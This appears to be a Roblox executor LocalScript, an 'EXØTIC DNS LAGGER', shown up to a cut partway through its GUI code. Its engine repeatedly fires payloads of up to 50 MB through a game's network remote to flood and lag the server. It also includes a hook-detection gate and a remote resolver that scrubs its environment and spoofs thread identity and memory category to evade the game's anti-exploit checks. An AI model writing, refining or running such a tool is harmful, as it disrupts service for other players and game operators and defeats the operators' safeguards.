-- EXØTIC • DNS LAGGER  /  interfaz local
-- Roblox Studio · StarterPlayer > StarterPlayerScripts > LocalScript
-- Power y Delay modulan la onda y, a la vez, el paquete real que se manda al servidor.
-- Arrastra el encabezado. El candado fija la posición y la flecha pliega el panel.
-- Toca una cifra para editarla. F alterna la visualización hasta que elijas otra tecla.

local Players = game:GetService("Players")
local Input = game:GetService("UserInputService")
local Run = game:GetService("RunService")
local Tweens = game:GetService("TweenService")

-- ═══════════════════════════════════════════════════════════════════════════════════
-- PUERTA DE INTEGRIDAD
-- Solo aborta con una deteccion AFIRMATIVA de hook; un primitivo que el executor no
-- expone se trata como "no se puede saber" y se deja pasar.
-- ═══════════════════════════════════════════════════════════════════════════════════
local function integrityCheck()
    local isfh = isfunctionhooked
    if type(isfh) ~= "function" and type(syn) == "table" then isfh = syn.isfunctionhooked end
    local isCC = iscclosure

    local watched = {}
    local function add(fn) if type(fn) == "function" then watched[#watched+1] = fn end end
    add(loadstring)
    add(Instance.new)
    add(game.GetService)
    add(game.FindFirstChild)
    local okRe, re = pcall(Instance.new, "RemoteEvent")
    if okRe and typeof(re) == "Instance" then
        add(re.FireServer)
        pcall(function() re:Destroy() end)
    end

    if type(isfh) == "function" then
        for _, fn in ipairs(watched) do
            local ok, hooked = pcall(isfh, fn)
            if ok and hooked == true then return false end
        end
    end

    if type(isCC) == "function" then
        local natives = { Instance.new, game.GetService, game.FindFirstChild }
        local okRe2, re2 = pcall(Instance.new, "RemoteEvent")
        if okRe2 and typeof(re2) == "Instance" then
            natives[#natives+1] = re2.FireServer
            pcall(function() re2:Destroy() end)
        end
        for _, fn in ipairs(natives) do
            if type(fn) == "function" then
                local ok, isC = pcall(isCC, fn)
                if ok and isC == false then return false end
            end
        end
    end

    if type(getrawmetatable) == "function" and type(isCC) == "function" then
        local okMt, mt = pcall(getrawmetatable, game)
        if okMt and type(mt) == "table" then
            local nc = rawget(mt, "__namecall")
            if type(nc) == "function" then
                local okC, isC = pcall(isCC, nc)
                if okC and isC == false then return false end
            end
        end
    end

    return true
end
if not integrityCheck() then return end

local player = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")
local guiName = "ExoticDNSVisual"
local previous = playerGui:FindFirstChild(guiName)
if previous and previous:IsA("ScreenGui") then previous:Destroy() end

local rgb, pt, xy = Color3.fromRGB, UDim2.fromOffset, Vector2.new
local white = rgb(255,255,255)
local ink, lilac, muted = rgb(246,244,255), rgb(198,166,255), rgb(177,168,204)
local mint, dark, violet = rgb(93,243,202), rgb(15,13,28), rgb(136,79,255)
local rim, well = rgb(72,59,101), rgb(19,15,34)
local W, H, MW, MH = 360, 276, 208, 58
local live = {}
local visual = {enabled=false, power=4.2, delay=0.151, key=Enum.KeyCode.F, motion=true,
    locked=false, compact=false, zoom=1, page="main"}

-- ═══════════════════════════════════════════════════════════════════════════════════
-- MOTOR DE LAG  (los paquetes reales · la interfaz de arriba solo lo gobierna)
--
-- Un buffer crudo por ciclo, enviado como unico argumento de FireServer. power son
-- bytes (la cifra de la interfaz va en millones) y delay son segundos entre ciclos.
-- La resolucion del remote es 809 → slot 6 → nombre hasheado, y se reintenta sola.
-- ═══════════════════════════════════════════════════════════════════════════════════
local ReplicatedStorage = game:GetService("ReplicatedStorage")

local ENGINE_POWER_MIN, ENGINE_POWER_MAX = 100000, 50000000
local ENGINE_DELAY_MIN, ENGINE_DELAY_MAX = 0.01, 10

local Engine = {}
Engine.running = false
Engine.thread = nil
Engine.remote = nil
Engine.resolving = false
Engine.fires = 0
Engine.lastError = nil
Engine.startedAt = 0
Engine.power = 4200000
Engine.delay = 0.151
Engine.custom = 0.151
Engine.customPower = 4200000
Engine.cache = nil
Engine.cacheKey = nil

-- [remote plano c6425381-a7ec-4433-aaf9-4992e641a82c | source: getRemote() del operador]
-- Resolver por nombre hasheado: entorno limpio + hilo limpio + categoria de memoria, para
-- que el hashName del juego no detecte una pila de executor. Ultimo recurso.
local function getRemote()
    local NAME = "c6425381-a7ec-4433-aaf9-4992e641a82c"
    local KIND = "auto"
    local IDENTITY = 8
    local MEMORY_CATEGORY = "Packages.Net"
    local TIMEOUT = 13
    local ORDER = { "RemoteEvent", "RemoteFunction", "UnreliableRemoteEvent" }

    local store = getgenv and select(2, pcall(getgenv)) or nil
    local cacheKey = NAME .. "/" .. KIND
    if type(store) == "table" then
        local hit = rawget(store, "__getRemoteCache")
        if type(hit) == "table" and hit[cacheKey] then
            return hit[cacheKey].name, hit[cacheKey].remote
        end
    end

    local setIdentity = setthreadidentity or setidentity or set_thread_identity
    local getIdentity = getthreadidentity or getidentity or get_thread_identity

    local BLOCK = {
        "cloneref", "getrenv", "getgenv", "getreg", "getgc", "getupvalues", "getupvalue",
        "setupvalue", "getconstants", "getproto", "getnamecallmethod", "setnamecallmethod",
        "superflow_bytecode", "hookfunction", "hookmetamethod", "newcclosure", "clonefunction",
        "getrawmetatable", "setrawmetatable", "setreadonly", "isreadonly", "getsenv",
        "getcallingscript", "getscriptclosure", "getinstances", "getnilinstances",
        "getloadedmodules", "getconnections", "firesignal", "checkcaller", "islclosure",
        "iscclosure", "setthreadidentity", "getthreadidentity", "request", "http_request",
        "setclipboard", "writefile", "readfile", "listfiles", "loadstring", "decompile",
        "saveinstance", "gethui", "identifyexecutor", "syn",
    }
    local STANDARD = {
        "assert", "error", "pcall", "xpcall", "select", "type", "typeof", "tostring",
        "tonumber", "ipairs", "pairs", "next", "rawget", "rawset", "rawequal", "setmetatable",
        "getmetatable", "unpack", "print", "warn", "require", "getfenv", "setfenv", "string",
        "table", "math", "os", "coroutine", "debug", "bit32", "buffer", "utf8", "task", "game",
        "workspace", "Instance", "Enum", "Vector2", "Vector3", "CFrame", "Color3", "UDim",
        "UDim2", "Ray", "TweenInfo", "NumberRange", "Random", "DateTime", "tick", "time",
        "wait", "spawn",
    }

    local function dirtyNames(env)
        local found = {}
        for _, key in ipairs(BLOCK) do
            local ok, value = pcall(function() return env[key] end)
            if ok and value ~= nil then table.insert(found, key) end
        end
        return found
    end

    local cleanEnv
    do
        local renv
        if getrenv then
            local ok, env = pcall(getrenv)
            if ok and type(env) == "table" then renv = env end
        end
        if renv and #dirtyNames(renv) == 0 then
            cleanEnv = renv
        else
            local source = renv or (getgenv and getgenv()) or _G
            local env = {}
            pcall(function()
                for key, value in pairs(source) do env[key] = value end
            end)
            for _, key in ipairs(STANDARD) do
                if env[key] == nil then
                    local ok, value = pcall(function() return source[key] end)
                    if ok then env[key] = value end
                end
            end
            for _, key in ipairs(BLOCK) do env[key] = nil end
            env._G = env
            env.shared = {}
            env.script = nil
            for _, key in ipairs({ "pcall", "getfenv", "type", "typeof", "table", "string" }) do
                if env[key] == nil then env = nil break end
            end
            cleanEnv = env
        end
    end
    if not cleanEnv then return nil, "sin entorno limpio utilizable" end

    local function scrub(fn)
        if setfenv then pcall(setfenv, fn, cleanEnv) end
        return fn
    end

    local function onCleanThread(fn)
        local out, failure, finished
        local callerIdentity
        if getIdentity then
            local ok, value = pcall(getIdentity)
            if ok and type(value) == "number" then callerIdentity = value end
        end
        local function restore()
            if setIdentity and callerIdentity then pcall(setIdentity, callerIdentity) end
        end
        local body = function()
            if setIdentity then pcall(setIdentity, IDENTITY) end
            if setfenv then pcall(setfenv, 0, cleanEnv) end
            if debug and debug.setmemorycategory then pcall(debug.setmemorycategory, MEMORY_CATEGORY) end
            local ok, result = pcall(fn)
            if ok then out = result else failure = result end
            finished = true
        end
        scrub(body)
        local thread = coroutine.create(body)
        local resumed, err = coroutine.resume(thread)
        restore()
        if not resumed then return nil, tostring(err) end
        local waited = 0
        while not finished and waited < TIMEOUT do
            task.wait(0.05)
            waited += 0.05
            restore()
        end
        restore()
        if not finished then return nil, "sin respuesta tras " .. TIMEOUT .. "s" end
        return out, failure
    end

    local function looksLikeNet(value)
        if type(value) ~= "table" then return false end
        local ok, result = pcall(function()
            return type(rawget(value, "RemoteEvent")) == "function"
                and type(rawget(value, "RemoteFunction")) == "function"
        end)
        return ok and result == true
    end

    local Net
    if getgc then
        local ok, objects = pcall(getgc, true)
        if ok and type(objects) == "table" then
            for _, obj in ipairs(objects) do
                if looksLikeNet(obj) then Net = obj break end
            end
        end
    end
    if not Net then
        local packages = ReplicatedStorage:FindFirstChild("Packages")
        local module = packages and packages:FindFirstChild("Net")
        if not module then return nil, "ReplicatedStorage.Packages.Net no esta" end
        local require1 = function() return require(module) end
        scrub(require1)
        local result = onCleanThread(require1)
        if not looksLikeNet(result) then return nil, "no se pudo obtener un Net utilizable" end
        Net = result
    end

    local kinds = (KIND == "auto") and ORDER or { KIND }
    local reasons = {}
    for _, kind in ipairs(kinds) do
        local getter = rawget(Net, kind)
        if type(getter) ~= "function" then
            table.insert(reasons, kind .. ": sin getter")
        else
            local call = function() return getter(Net, NAME) end
            scrub(call)
            local remote, failure = onCleanThread(call)
            if remote ~= nil then
                local full = tostring(remote)
                pcall(function() full = remote.Name end)
                if type(store) == "table" then
                    local cache = rawget(store, "__getRemoteCache")
                    if type(cache) ~= "table" then
                        cache = {}
                        pcall(function() store.__getRemoteCache = cache end)
                    end
                    cache[cacheKey] = { name = full, remote = remote }
                end
                return full, remote
            end
            table.insert(reasons, kind .. ": " .. tostring(failure))
        end
    end
    return nil, "ningun remote " .. NAME .. " -- " .. table.concat(reasons, " | ")
end

if getgenv then getgenv().getRemote = getRemote end

-- [remote dns/packet | source: CZ Hub "unpatched dns/packet remotes" | indice 809]
-- 809 es el primario; el slot 6 y el resolver hasheado quedan detras para que una build
-- reordenada degrade al comportamiento anterior en vez de quedarse sin remote.
local Event = nil

local function resolveSlot(idx)
    local ok, r = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        if not pkgs then return nil end
        local net = pkgs:WaitForChild("Net", 5)
        if not net then return nil end
        local e = net:GetChildren()[idx]
        if e and typeof(e) == "Instance" then return e end
        return nil
    end)
    if ok and typeof(r) == "Instance" then return r end
    return nil
end

local function resolveHashed()
    local ok, _, remote = pcall(getRemote)
    if ok and typeof(remote) == "Instance" then return remote end
    return nil
end

local function resolveRemote()
    Event = resolveSlot(809) or resolveSlot(6) or resolveHashed()
    return Event
end

local function tryResolveAsync()
    if Engine.resolving then return end
    Engine.resolving = true
    task.spawn(function()
        local r = resolveRemote()
        if r then Engine.remote = r end
        Engine.resolving = false
    end)
end

local function buildBuffer(n)
    local ok, b = pcall(function() return buffer.create(n) end)
    if ok and b then return b end
    return string.rep("\0", n)
end

function Engine.buildCurrent()
    local key = tostring(Engine.power)
    if Engine.cache ~= nil and Engine.cacheKey == key then return Engine.cache end
    Engine.cache = buildBuffer(Engine.power)
    Engine.cacheKey = key
    return Engine.cache
end

function Engine.fireOnce()
    if not Engine.remote then
        Engine.lastError = "no remote"
        return false
    end
    local payload = Engine.buildCurrent()
    if payload == nil then
        Engine.lastError = "no payload"
        return false
    end
    local ok, err = pcall(function() Engine.remote:FireServer(payload) end)
    if ok then
        Engine.fires += 1
        Engine.lastError = nil
        return true
    end
    Engine.lastError = tostring(err)
    return false
end

function Engine.start()
    if Engine.running then return end
    Engine.running = true
    Engine.startedAt = os.clock()
    tryResolveAsync()
    Engine.thread = task.spawn(function()
        while Engine.running do
            if Engine.remote then
                pcall(Engine.fireOnce)
                if Engine.delay > 0 then task.wait(Engine.delay) else Run.Heartbeat:Wait() end
            else
                tryResolveAsync()
                task.wait(0.2)
            end
        end
    end)
end

function Engine.stop()
    Engine.running = false
    if Engine.thread then pcall(task.cancel, Engine.thread) end
    Engine.thread = nil
end

-- vuelca la cifra de la interfaz al motor: power va en millones, el motor en bytes
local function pushValues()
    Engine.customPower = math.clamp(math.floor(visual.power * 1000000 + 0.5), ENGINE_POWER_MIN, ENGINE_POWER_MAX)
    Engine.custom = math.clamp(visual.delay, ENGINE_DELAY_MIN, ENGINE_DELAY_MAX)
    Engine.power, Engine.delay = Engine.customPower, Engine.custom
end

local function connect(signal, callback)
    table.insert(live, signal:Connect(callback))
end
local function new(kind, parent, props)
    local obj = Instance.new(kind)
    for k,v in pairs(props) do obj[k]=v end
    obj.Parent=parent
    return obj
end
local gui = new("ScreenGui",playerGui,{Name=guiName, DisplayOrder=18, ResetOnSpawn=false,
    ZIndexBehavior=Enum.ZIndexBehavior.Sibling, ScreenInsets=Enum.ScreenInsets.CoreUISafeInsets})
local function cleanup()
    Engine.stop()
    for _,link in ipairs(live) do link:Disconnect() end
    table.clear(live)
end
gui.Destroying:Connect(cleanup)
connect(script.Destroying,function() gui:Destroy() end)
local function animate(obj,props,duration)
    if not visual.motion then
        for k,v in pairs(props) do obj[k]=v end
        return
    end
    Tweens:Create(obj,TweenInfo.new(duration or 0.16,Enum.EasingStyle.Quart,Enum.EasingDirection.Out),props):Play()
end
local function round(obj,r)
    if r and r>0 then new("UICorner",obj,{CornerRadius=UDim.new(0,r)}) end
    return obj
end
local function frame(parent,name,x,y,w,h,color,r,trans)
    return round(new("Frame",parent,{Name=name,Position=pt(x,y),Size=pt(w,h),BorderSizePixel=0,
        BackgroundColor3=color or white, BackgroundTransparency=color and (trans or 0) or 1}),r)
end
local function edge(obj,color,width,trans)
    return new("UIStroke",obj,{ApplyStrokeMode=Enum.ApplyStrokeMode.Border,
        Color=color,Thickness=width or 1,Transparency=trans or 0})
end
local function palette(colors)
    local list={}
    for i,c in ipairs(colors) do list[i]=ColorSequenceKeypoint.new((i-1)/(#colors-1),c) end
    return ColorSequence.new(list)
end
local function gradient(obj,colors,angle)
    return new("UIGradient",obj,{Color=palette(colors),Rotation=angle or 0})
end
local function label(p,name,str,x,y,w,h,size,color,align,font)
    return new("TextLabel",p,{Name=name,BackgroundTransparency=1,Position=pt(x,y),Size=pt(w,h),
        Font=font or Enum.Font.GothamBold,Text=str,TextSize=size, TextColor3=color or ink,
        TextXAlignment=align or Enum.TextXAlignment.Center,TextYAlignment=Enum.TextYAlignment.Center,BorderSizePixel=0})
end
local left=Enum.TextXAlignment.Left
local function button(p,name,x,y,w,h,c,r)
    local b=round(new("TextButton",p,{Name=name,Text="",AutoButtonColor=false,Size=pt(w,h),
        AnchorPoint=xy(.5,.5),Position=pt(x+w/2,y+h/2),BorderSizePixel=0,
        BackgroundColor3=c or white,BackgroundTransparency=c and 0 or 1}),r)
    local scale=new("UIScale",b,{Scale=1})
    local function press(input)
        return input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch
    end
    b.InputBegan:Connect(function(i) if press(i) then animate(scale,{Scale=.964},.08) end end)
    b.InputEnded:Connect(function(i) if press(i) then animate(scale,{Scale=1}) end end)
    b.MouseLeave:Connect(function() animate(scale,{Scale=1}) end)
    return b
end
local function circle(p,name,x,y,d,c,a)
    return frame(p,name,x-d/2,y-d/2,d,d,c,d/2,a)
end
local function line(p,x1,y1,x2,y2,t,c,a)
    local dx,dy=x2-x1,y2-y1
    local len=math.sqrt(dx*dx+dy*dy)+.4
    local f=frame(p,"Line",(x1+x2-len)/2,(y1+y2-t)/2,len,t,c,t/2,a)
    f.Rotation=math.deg(math.atan2(dy,dx))
    return f
end
local function ring(p,x,y,d,t,c)
    local f=circle(p,"Ring",x,y,d,nil)
    return edge(f,c,t)
end
local function flare(p,x,y,r)
    line(p,x-r*.68,y,x+r*.68,y,1,lilac,.3)
    line(p,x,y-r,x,y+r,1,white,.24)
    circle(p,"Star",x,y,2,white)
end
local function mark(p,cx,cy)
    local orb=circle(p,"Planet",cx,cy,40,white)
    gradient(orb,{rgb(196,156,255),rgb(119,61,237),rgb(53,26,118),rgb(21,14,47)},62)
    gradient(edge(orb,white,1.1),{white,lilac,rgb(93,51,183)},50)
    -- Anillo inclinado en torno a la Ø.
    local function orbit(phi)
        local a=math.rad(phi)
        return cx+26*math.cos(a)+2.35*math.sin(a),cy-9.5*math.cos(a)+6.45*math.sin(a)
    end
    local x,y=orbit(-39)
    for j=1,22 do
        local u,v=orbit(-39+j*(258/22))
        line(p,x,y,u,v,1.35,j<8 and white or lilac,(j>6 and j<17) and .65 or .05)
        x,y=u,v
    end
    ring(p,cx,cy,19,4,white)
    line(p,cx-10,cy+13,cx+10,cy-13,3.8,white)
    flare(p,cx+18,cy-15,4)
end
local function gear(p,x,y)
    for n=0,2 do
        local yy=y+6*(n-1)
        line(p,x-8,yy,x+8,yy,1.7,ink)
        circle(p,"Dial",x+(n==1 and 4 or -3),yy,5,ink)
    end
end
local function arrow(p,x,y,up)
    local s=up and 1 or -1
    line(p,x-7,y+3*s,x,y-3*s,2.4,ink)
    line(p,x,y-3*s,x+7,y+3*s,2.4,ink)
end
local function bolt(p,x,y)
    line(p,x+2,y-8,x-5,y+1,2.6,lilac)
    line(p,x-5,y+1,x+5,y-1,2.6,lilac)
    line(p,x+5,y-1,x-2,y+8,2.6,lilac)
end
local function clockIcon(p,x,y)
    ring(p,x,y,15,1.7,lilac)
    line(p,x,y-5,x,y,1.8,lilac)
    line(p,x,y,x+3.5,y+2,1.8,lilac)
end
local function keyboard(p,x,y)
    edge(frame(p,"Keyboard",x-10,y-7,20,14,nil,3),lilac,1.5)
    for i=-1,1 do
        for j=0,1 do circle(p,"Key",x+i*5,y-3+j*3,1.8,lilac) end
    end
    line(p,x-4,y+3.5,x+4,y+3.5,1.4,lilac)
end
local function powerSymbol(p,x,y,c)
    local parts={}
    local ax,ay
    for i=0,16 do
        local a=math.rad(38+i*284/16)
        local bx,by=x+8*math.sin(a),y-8*math.cos(a)
        if i>0 then
            local piece=frame(p,"Arc",(ax+bx)/2-2.25,(ay+by)/2-1.22,4.5,2.44,c,1)
            piece.Rotation=math.deg(math.atan2(by-ay,bx-ax))
            table.insert(parts,piece)
        end
        ax,ay=bx,by
    end
    table.insert(parts,line(p,x,y-10,x,y-1,2.5,c))
    return parts
end

local viewport=new("Frame",gui,{Name="SafeArea",BackgroundTransparency=1,Size=UDim2.fromScale(1,1)})
local anchor=frame(viewport,"Anchor",0,0,W,H)
local scale=new("UIScale",anchor,{Scale=1})
local function shell(name,w,h,r)
    local outer=frame(anchor,name,0,0,w,h)
    for i=3,1,-1 do
        local pad=i*2
        frame(outer,"Shade",-pad,3-pad*.6,w+pad*2,h+pad*1.6,rgb(4,2,14),r+pad,.86)
    end
    local base=frame(outer,"Glass",0,0,w,h,white,r)
    gradient(base,{rgb(43,29,76),rgb(24,18,42),rgb(16,14,30),rgb(22,16,39)},68)
    local border=edge(base,white,1.35)
    gradient(border,{rgb(209,181,255),rgb(132,79,239),rgb(79,57,122),rgb(161,110,255)},29)
    return outer,base
end
local full,panel=shell("Full",W,H,23)
local mini,pill=shell("Mini",MW,MH,22)
mini.Visible=false
local header=frame(panel,"Header",0,0,W,63)
local function sky(p)
    local stars={{14,19,1},{65,11,1.5},{112,7,1},{150,22,1.5},{179,10,1.6},{183,38,1},{198,53,1.6},{215,23,1},
        {160,53,1},{239,8,1.4},{273,54,1},{306,8,1},{349,49,1.5},{68,57,1.5},{214,42,1.3},{336,10,1}}
    for _,item in ipairs(stars) do circle(p,"Dust",item[1],item[2],item[3],white,.32) end
    for m=0,2 do
        local xx,yy=153+m*15,60
        for j=1,9 do
            local x=xx+9
            local y=yy-2.2-j*.74+m*.35
            line(p,xx,yy,x,y,m==1 and 1.6 or 1,lilac,.9-math.sin(j*.32)*.15)
            xx,yy=x,y
        end
    end
    flare(p,191,25,3)
    flare(p,168,44,2.5)
end
sky(header)
local grab=frame(header,"Drag",0,0,217,62)
grab.Active=true
mark(grab,42,32)
label(grab,"Wordmark","EXØTIC",77,9,130,27,21,ink,left,Enum.Font.GothamBlack)
label(grab,"Subtitle","DNS LAGGER",78,34,124,18,11,lilac,left)
local function tool(p,name,x,y)
    local b=button(p,name,x,y,36,36,white,14)
    gradient(b,{rgb(59,47,85),rgb(33,26,52)},83)
    edge(b,rgb(101,83,140),1,.25)
    return b
end
local adjust, lock, fold=tool(header,"Settings",220,14), tool(header,"Lock",264,14), tool(header,"Minimize",308,14)
gear(adjust,18,18)
local lockLoop=ring(lock,21,14,11,2,ink).Parent
local lockFill=frame(lock,"Cover",11,15,19,7,rgb(46,37,69),3)
local lockBody=frame(lock,"Padlock",11,16,14,11,ink,3)
circle(lockBody,"Hole",7,5,3,dark)
line(lockBody,7,5,7,8,1.5,dark)
arrow(fold,18,18,true)

local pages={}
local function page(name)
    local v=frame(panel,name,14,64,332,198)
    pages[name]=v
    v.Visible=name=="main"
    return v
end
local main=page("main")
local settings=page("settings")
local keys=page("keys")
local numeric=page("numeric")
local function card(p,name,x,y,w,h)
    local b=button(p,name,x,y,w,h,white,14)
    gradient(b,{rgb(44,37,65),rgb(34,28,52)},72)
    edge(b,rim,1)
    return b
end
local function inset(p,x,y,w,h)
    local v=frame(p,"Inset",x,y,w,h,well,10)
    edge(v,rgb(85,67,117),1,.2)
    return v
end

-- Indicadores locales. Solo se consulta la estadística ya disponible en Roblox.
local stats=frame(main,"Stats",0,0,332,35,rgb(14,12,27),12,.13)
edge(stats,rgb(66,51,95),1)
circle(stats,"Halo",18,17.5,16,mint,.87)
circle(stats,"Signal",18,17.5,7,mint)
local fps=label(stats,"FPS","-- FPS",32,0,63,35,13,mint,left)
local ping=label(stats,"Ping","-- ms",268,0,61,35,13,ink,left)
for i=0,3 do
    local h=4+i*3
    frame(stats,"Reception",244+i*4,24-h,2.6,h,lilac,1.3)
end
local bars={}
for i=1,27 do
    local bar=frame(stats,"Wave"..i,96+(i-1)*5.05,17.5,2.9,5,lilac,1.45)
    bar.AnchorPoint=xy(.5,.5)
    bars[i]=bar
end
local activate=button(main,"Activate",0,45,332,49,white,15)
local actionPaint=gradient(activate,{violet,lilac})
local actionEdge=edge(activate,rgb(191,155,255),1)
frame(activate,"Shine",16,0,300,1,white,1,.65)
for _,sign in ipairs({-1,1}) do
    for i=0,2 do
        local x=166+sign*(126+i*8)
        line(activate,x,17,x-sign*6,24.5,2.7,white,.59+i*.13)
        line(activate,x-sign*6,24.5,x,32,2.7,white,.59+i*.13)
    end
end
local glyph=frame(activate,"PowerMark",0,0,20,20)
local iconParts=powerSymbol(glyph,10,10,white)
local caption=label(activate,"Caption","Activate",0,0,150,49,19,white,nil,Enum.Font.GothamBold)
local power=card(main,"Power",0,104,161,45)
local delay=card(main,"Delay",171,104,161,45)
bolt(power,19,22.5)
clockIcon(delay,19,22.5)
label(power,"Label","Power",34,0,60,45,14,ink,left)
label(delay,"Label","Delay",34,0,60,45,14,ink,left)
local powerText=label(inset(power,91,6,64,33),"PowerValue","4.2",0,0,64,33,15,lilac)
local delayText=label(inset(delay,91,6,64,33),"DelayValue","0.151",0,0,64,33,15,lilac)
local bind=card(main,"Keybind",0,159,332,39)
keyboard(bind,21,19.5)
label(bind,"Label","Keybind",40,0,80,39,14,ink,left)
local cap=inset(bind,262,5,64,29)
local shortcut=label(cap,"Shortcut","F",0,-1,64,29,15,lilac)
line(cap,23,25,41,25,1.3,lilac,.55)

-- La cápsula mantiene el interruptor aun con el panel plegado.
local smallGrab=frame(pill,"Drag",0,0,107,MH)
smallGrab.Active=true
mark(smallGrab,33,29)
label(smallGrab,"Wordmark","EXØTIC",63,10,62,21,13,ink,left,Enum.Font.GothamBlack)
local status=label(smallGrab,"Status","OFF",64,28,50,18,11,muted,left)
local miniButton=button(pill,"QuickToggle",115,5,48,48)
local function toggle(p,x,y)
    local track=frame(p,"Track",x,y,40,23,rgb(82,73,109),12)
    local knob=circle(track,"Knob",11.5,11.5,17,white)
    return function(on,onColor)
        animate(track,{BackgroundColor3=on and (onColor or violet) or rgb(82,73,109)})
        animate(knob,{Position=pt(on and 20 or 3,3)})
    end
end
local switchMini=toggle(miniButton,4,12.5)
local unfold=button(pill,"Expand",164,7,40,44)
arrow(unfold,19,22,false)

-- Páginas secundarias. Las opciones se guardan en memoria durante esta sesión.
local function heading(p,str)
    return label(p,"Title",str,2,0,320,26,17,ink,left)
end
local function action(p,name,str,x,y,w,primary)
    local btn=button(p,name,x,y,w,41,white,13)
    if primary then
        gradient(btn,{rgb(111,58,224),rgb(148,85,255)},17)
        edge(btn,rgb(177,134,251))
    else
        gradient(btn,{rgb(52,42,76),rgb(37,30,57)},70)
        edge(btn,rim)
    end
    label(btn,"Label",str,0,0,w,41,14,ink)
    return btn
end
local function step(p,name,x,y,size,plus)
    local b=button(p,name,x,y,size,size,rgb(62,48,93),12)
    edge(b,rgb(104,80,155))
    local c=size/2
    line(b,c-6,c,c+6,c,2.4,ink)
    if plus then line(b,c,c-6,c,c+6,2.4,ink) end
    return b
end
heading(settings,"Ajustes")
local sizes=frame(settings,"Size",0,34,332,51,rgb(39,31,59),14)
edge(sizes,rim)
label(sizes,"Label","Escala",14,0,123,51,14,ink,left)
local smaller=step(sizes,"Smaller",166,6,39,false)
local bigger=step(sizes,"Bigger",287,6,39,true)
local percent=label(sizes,"Percentage","100%",205,0,82,51,15,lilac)
local motion=card(settings,"Motion",0,94,332,50)
label(motion,"Label","Animaciones",14,0,201,50,14,ink,left)
local switchMotion=toggle(motion,278,13.5)
local reset=action(settings,"Reset","Restablecer",0,157,161,false)
local done=action(settings,"Done","Listo",171,157,161,true)
heading(keys,"Elegir tecla")
local cancelKeys=button(keys,"CancelKey",239,-5,93,36)
label(cancelKeys,"Label","Cancelar",0,0,91,36,13,lilac,Enum.TextXAlignment.Right)
local keyButtons={}
for row,letters in ipairs({"QWERTYUIOP","ASDFGHJKL","ZXCVBNM"}) do
    local start=(332-(#letters*33-4))/2
    for i=1,#letters do
        local letter=letters:sub(i,i)
        local k=button(keys,"Letter"..letter,start+(i-1)*33,33+(row-1)*54,29,47,rgb(47,37,71),9)
        edge(k,rim)
        label(k,"Label",letter,0,0,29,47,14,ink)
        keyButtons[letter]=k
    end
end

local fieldTitle=heading(numeric,"Power")
local fieldNote=label(numeric,"Purpose","",100,0,230,26,12,muted,Enum.TextXAlignment.Right)
local sub=step(numeric,"Minus",0,37,50,false)
local add=step(numeric,"Plus",282,37,50,true)
local entry=new("TextBox",numeric,{Name="Value",Position=pt(60,37),Size=pt(212,50),
    BorderSizePixel=0, BackgroundColor3=well, TextColor3=lilac, TextSize=22, Font=Enum.Font.GothamBold,
    ClearTextOnFocus=false, MultiLine=false, Text="",PlaceholderText="0"})
round(entry,13)
local entryStroke=edge(entry,rgb(104,77,153))
local slider=frame(numeric,"Slider",0,93,332,44)
slider.Active=true
local track=frame(slider,"Trail",9,15,314,5,rgb(64,53,90),3)
local fill=frame(track,"Fill",0,0,1,5,violet,3)
local thumb=circle(track,"Point",0,2.5,15,ink)
edge(thumb,violet,2.4)
local lower=label(slider,"Low","0",8,26,100,20,11,muted,left)
local upper=label(slider,"High","10",222,26,102,20,11,muted,Enum.TextXAlignment.Right)
local cancelValue=action(numeric,"CancelValue","Cancelar",0,157,161,false)
local applyValue=action(numeric,"ApplyValue","Listo",171,157,161,true)

-- Mantiene el panel dentro del área utilizable al girar el móvil o cambiar la escala.
local posX,posY=1,0
local drag,slide=nil,nil
local function layout()
    local vp=viewport.AbsoluteSize
    if vp.X<1 or vp.Y<1 then return end
    local margin=math.min(12,vp.X*.04,vp.Y*.04)
    local small=Input.TouchEnabled and not Input.MouseEnabled
    local ideal=small and math.clamp(vp.X*.39/W,.86,1) or 1
    local factor=math.min(ideal*visual.zoom,(vp.X-2*margin)/W,(vp.Y-2*margin)/H)
    scale.Scale=factor
    local w,h=visual.compact and MW or W,visual.compact and MH or H
    local freeX=math.max(0,vp.X-w*factor-2*margin)
    local freeY=math.max(0,vp.Y-h*factor-2*margin)
    anchor.Size=pt(w,h)
    anchor.Position=pt(math.round(margin+posX*freeX),math.round(margin+posY*freeY))
    return freeX,freeY
end
local function pointer(i)
    return i.UserInputType==Enum.UserInputType.Touch or i.UserInputType==Enum.UserInputType.MouseButton1
end
local function moves(source,i)
    return (source.UserInputType==Enum.UserInputType.Touch and i==source)
        or (source.UserInputType==Enum.UserInputType.MouseButton1 and i.UserInputType==Enum.UserInputType.MouseMovement)
end
local function grabHeader(i)
    if not pointer(i) or visual.locked or slide then return end
    local fx,fy=layout()
    if fx then drag={start=i.Position,x=posX,y=posY,fx=fx,fy=fy,input=i} end
end
grab.InputBegan:Connect(grabHeader)
smallGrab.InputBegan:Connect(grabHeader)
viewport:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
    drag,slide=nil,nil
    layout()
end)

local function open(name)
    drag,slide=nil,nil
    if name~="numeric" and entry:IsFocused() then entry:ReleaseFocus() end
    visual.page=name
    for id,v in pairs(pages) do v.Visible=(id==name) end
    local v=pages[name]
    if visual.motion then v.Position=pt(14,70) end
    animate(v,{Position=pt(14,64)},.18)
    animate(adjust,{BackgroundColor3=name=="settings" and rgb(209,160,255) or white})
end
local function setMini(on)
    if visual.page~="main" then open("main") end
    drag,slide=nil,nil
    visual.compact=on
    full.Visible=not on
    mini.Visible=on
    layout()
    local target=on and mini or full
    if visual.motion then target.Position=pt(0,4) end
    animate(target,{Position=pt(0,0)},.2)
end
local function paintLock()
    animate(lockLoop,{Position=pt(visual.locked and 12.5 or 15.5,8.5)})
    animate(lockBody,{BackgroundColor3=visual.locked and mint or ink})
    lockFill.BackgroundTransparency=visual.locked and 1 or 0
    lockLoop:FindFirstChildOfClass("UIStroke").Color=visual.locked and mint or ink
end
local function showPrefs()
    percent.Text=string.format("%d%%",math.round(100*visual.zoom))
    switchMotion(visual.motion)
    powerText.Text=string.format("%.1f",visual.power)
    delayText.Text=string.format("%.3f",visual.delay)
    shortcut.Text=visual.key.Name
    for letter,b in pairs(keyButtons) do
        b.BackgroundColor3=visual.key.Name==letter and violet or rgb(47,37,71)
    end
end

local phase=0
local function drawWave()
    local amplitude=visual.enabled and (3+visual.power*.97) or 6.6
    for i,b in ipairs(bars) do
